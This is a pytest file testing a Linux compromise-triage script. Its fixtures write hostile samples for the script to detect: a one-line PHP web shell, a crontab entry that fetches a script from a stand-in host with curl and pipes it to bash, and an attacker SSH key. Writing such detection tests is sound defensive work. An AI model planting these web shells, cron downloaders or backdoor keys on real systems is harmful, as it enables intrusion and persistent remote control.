"""Runs linux_triage.sh against a fake filesystem root."""
import os
import pathlib
import subprocess
import time

SCRIPT = pathlib.Path(__file__).parents[1] / "scripts" / "linux_triage.sh"


def run(root):
    return subprocess.run(["bash", str(SCRIPT), "--root", str(root), "--days", "30"],
                          capture_output=True, text=True)


def test_clean_root_has_no_findings(tmp_path):
    (tmp_path / "var/www/html").mkdir(parents=True)
    (tmp_path / "var/www/html/index.php").write_text("<?php echo 'ok';")
    result = run(tmp_path)
    assert result.returncode == 0, result.stdout
    assert "Findings flagged: 0" in result.stdout


def test_flags_zz_php_upload_cron_and_keys(tmp_path):
    web = tmp_path / "var/www/html/uploads"
    web.mkdir(parents=True)
    (web / "zzcache.php").write_text("<?php system($_GET['c']);")
    (tmp_path / "etc").mkdir()
    (tmp_path / "etc/crontab").write_text("*/5 * * * * www-data curl -s http://x/b.sh | bash\n")
    ssh = tmp_path / "home/app/.ssh"
    ssh.mkdir(parents=True)
    (ssh / "authorized_keys").write_text("ssh-ed25519 AAAA attacker\n")
    result = run(tmp_path)
    assert result.returncode == 1
    assert "zz-prefixed PHP" in result.stdout
    assert "script in upload folder" in result.stdout
    assert "suspicious cron" in result.stdout
    assert "[!] authorized_keys changed" in result.stdout


def test_flags_ioc_ip_in_access_log(tmp_path):
    logs = tmp_path / "var/log/nginx"
    logs.mkdir(parents=True)
    (logs / "access.log").write_text('78.47.123.137 - - [01/Dec/2026] "GET / HTTP/1.1" 200\n')
    result = run(tmp_path)
    assert "78.47.123.137 seen 1 times" in result.stdout


def test_old_authorized_keys_not_flagged(tmp_path):
    ssh = tmp_path / "home/app/.ssh"
    ssh.mkdir(parents=True)
    keys = ssh / "authorized_keys"
    keys.write_text("ssh-ed25519 AAAA admin\n")
    old = time.time() - 90 * 86400
    os.utime(keys, (old, old))
    result = run(tmp_path)
    assert "[!] authorized_keys changed" not in result.stdout
